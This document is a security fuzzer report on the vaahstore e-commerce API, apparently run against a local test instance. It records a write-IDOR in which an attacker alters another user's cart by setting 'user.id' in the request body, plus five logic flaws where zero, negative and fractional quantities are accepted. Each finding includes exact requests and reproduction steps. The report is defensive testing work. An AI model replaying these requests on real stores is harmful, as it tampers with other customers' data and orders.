# Fuzzer report — webreinvent-vaahstore

- Run id: `20261202-224001`
- LLM: **enabled**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| logic_param | 5 |
| write_idor | 1 |
| **total** | 6 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| write_idor | `POST /api/store/carts/generate` | `products.0.quantity` | `2` | write_idor |
| logic_param | `POST http://localhost:9039/api/store/carts/generate` | `products.0.quantity` | `0` | invariant |
| logic_param | `POST http://localhost:9039/api/store/carts/generate` | `products.0.quantity` | `-1` | invariant |
| logic_param | `POST http://localhost:9039/api/store/carts/generate` | `products.0.quantity` | `-1000` | invariant |
| logic_param | `POST http://localhost:9039/api/store/carts/generate` | `products.0.quantity` | `0.5` | invariant |
| logic_param | `POST http://localhost:9039/api/store/carts/generate` | `products.0.quantity` | `-9999999` | invariant |

## Confirmed findings (with evidence)

### write_idor — write-idor-1
- oracle: `write_idor`
- endpoint: `POST /api/store/carts/generate`
- candidate parameter/field: `products.0.quantity` = `2`
- detail: attacker (attacker) changed victim's 'data.data.0.products.0.pivot.quantity' 11 -> 13 (sent 2, added) at /api/store/carts/generate via body field 'user.id'=3
- repro:
  1. As victim: GET /api/store/carts -> 'data.data.0.products.0.pivot.quantity' = 11
  2. As attacker: POST /api/store/carts/generate with body['user.id']=3 (not the attacker's own id) and 'products.0.quantity'=2
  3. As victim: GET /api/store/carts -> 'data.data.0.products.0.pivot.quantity' = 13 = write-IDOR (attacker modified another user's object via a JSON body field)
- evidence:

  ```json
  owner_baseline: {'status': 200, 'size': 3830, 'body': {'success': True, 'data': {'current_page': 1, 'data': [{'id': 2, 'uuid': '75e9b717-7a8a-4135-a8a6-d8d707f14653', 'vh_user_id': 3, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-03 03:22:38', 'updated_at': '2026-12-03 03:22:38', 'deleted_at': …
  attacker_write_request: {'method': 'POST', 'url': 'http://localhost:9039/api/store/carts/generate', 'identity': 'attacker', 'body': {'user': {'id': 3}, 'products': [{'id': 2, 'variation_id': 2, 'vendor_id': 1, 'quantity': 2}]}}
  attacker_write_response: {'status': 200, 'size': 384, 'body': {'success': True, 'messages': ['vaahcms-general.saved_successfully'], 'data': {'id': 2, 'uuid': '75e9b717-7a8a-4135-a8a6-d8d707f14653', 'vh_user_id': 3, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-03 03:22:38', 'updated_at': '2026-12-03 03:…
  owner_readback_response: {'status': 200, 'size': 3830, 'body': {'success': True, 'data': {'current_page': 1, 'data': [{'id': 2, 'uuid': '75e9b717-7a8a-4135-a8a6-d8d707f14653', 'vh_user_id': 3, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-03 03:22:38', 'updated_at': '2026-12-03 03:22:38', 'deleted_at': …
  ```

### logic_param — logic-1
- oracle: `invariant`
- endpoint: `POST http://localhost:9039/api/store/carts/generate`
- candidate parameter/field: `products.0.quantity` = `0`
- detail: invariant 'products.0.quantity >= 1' broken: server accepted products.0.quantity=0 and completed the flow
- repro:
  1. PUT /api/store/carts/1/update
  2. POST /api/store/carts/generate
  3. GET /api/store/carts
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9039/api/store/carts/generate', 'identity': 'attacker', 'body': {'user': {'id': 1}, 'products': [{'id': 2, 'variation_id': 2, 'vendor_id': 1, 'quantity': 0}]}}
  mutating_response: {'status': 200, 'size': 383, 'body': {'success': True, 'messages': ['vaahcms-general.saved_successfully'], 'data': {'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:…
  final_response: {'status': 200, 'size': 3829, 'body': {'success': True, 'data': {'current_page': 1, 'data': [{'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:52:42', 'deleted_at': …
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9039/api/store/carts/generate`
- candidate parameter/field: `products.0.quantity` = `-1`
- detail: invariant 'products.0.quantity >= 1' broken: server accepted products.0.quantity=-1 and completed the flow
- repro:
  1. PUT /api/store/carts/1/update
  2. POST /api/store/carts/generate
  3. GET /api/store/carts
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9039/api/store/carts/generate', 'identity': 'attacker', 'body': {'user': {'id': 1}, 'products': [{'id': 2, 'variation_id': 2, 'vendor_id': 1, 'quantity': -1}]}}
  mutating_response: {'status': 200, 'size': 384, 'body': {'success': True, 'messages': ['vaahcms-general.saved_successfully'], 'data': {'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:…
  final_response: {'status': 200, 'size': 3831, 'body': {'success': True, 'data': {'current_page': 1, 'data': [{'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:52:42', 'deleted_at': …
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9039/api/store/carts/generate`
- candidate parameter/field: `products.0.quantity` = `-1000`
- detail: invariant 'products.0.quantity >= 1' broken: server accepted products.0.quantity=-1000 and completed the flow
- repro:
  1. PUT /api/store/carts/1/update
  2. POST /api/store/carts/generate
  3. GET /api/store/carts
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9039/api/store/carts/generate', 'identity': 'attacker', 'body': {'user': {'id': 1}, 'products': [{'id': 2, 'variation_id': 2, 'vendor_id': 1, 'quantity': -1000}]}}
  mutating_response: {'status': 200, 'size': 387, 'body': {'success': True, 'messages': ['vaahcms-general.saved_successfully'], 'data': {'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:…
  final_response: {'status': 200, 'size': 3837, 'body': {'success': True, 'data': {'current_page': 1, 'data': [{'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:52:42', 'deleted_at': …
  ```

### logic_param — logic-4
- oracle: `invariant`
- endpoint: `POST http://localhost:9039/api/store/carts/generate`
- candidate parameter/field: `products.0.quantity` = `0.5`
- detail: invariant 'products.0.quantity >= 1' broken: server accepted products.0.quantity=0.5 and completed the flow
- repro:
  1. PUT /api/store/carts/1/update
  2. POST /api/store/carts/generate
  3. GET /api/store/carts
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9039/api/store/carts/generate', 'identity': 'attacker', 'body': {'user': {'id': 1}, 'products': [{'id': 2, 'variation_id': 2, 'vendor_id': 1, 'quantity': 0.5}]}}
  mutating_response: {'status': 200, 'size': 383, 'body': {'success': True, 'messages': ['vaahcms-general.saved_successfully'], 'data': {'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:…
  final_response: {'status': 200, 'size': 3829, 'body': {'success': True, 'data': {'current_page': 1, 'data': [{'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:52:42', 'deleted_at': …
  ```

### logic_param — logic-5
- oracle: `invariant`
- endpoint: `POST http://localhost:9039/api/store/carts/generate`
- candidate parameter/field: `products.0.quantity` = `-9999999`
- detail: invariant 'products.0.quantity >= 1' broken: server accepted products.0.quantity=-9999999 and completed the flow
- repro:
  1. PUT /api/store/carts/1/update
  2. POST /api/store/carts/generate
  3. GET /api/store/carts
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9039/api/store/carts/generate', 'identity': 'attacker', 'body': {'user': {'id': 1}, 'products': [{'id': 2, 'variation_id': 2, 'vendor_id': 1, 'quantity': -9999999}]}}
  mutating_response: {'status': 200, 'size': 390, 'body': {'success': True, 'messages': ['vaahcms-general.saved_successfully'], 'data': {'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:…
  final_response: {'status': 200, 'size': 3843, 'body': {'success': True, 'data': {'current_page': 1, 'data': [{'id': 1, 'uuid': '7c9c4340-1054-4e6d-bac2-db2ceba043b0', 'vh_user_id': 1, 'vh_st_user_id': None, 'name': None, 'slug': None, 'is_active': None, 'meta': None, 'created_by': None, 'updated_by': None, 'deleted_by': None, 'created_at': '2026-12-01 16:52:42', 'updated_at': '2026-12-01 16:52:42', 'deleted_at': …
  ```
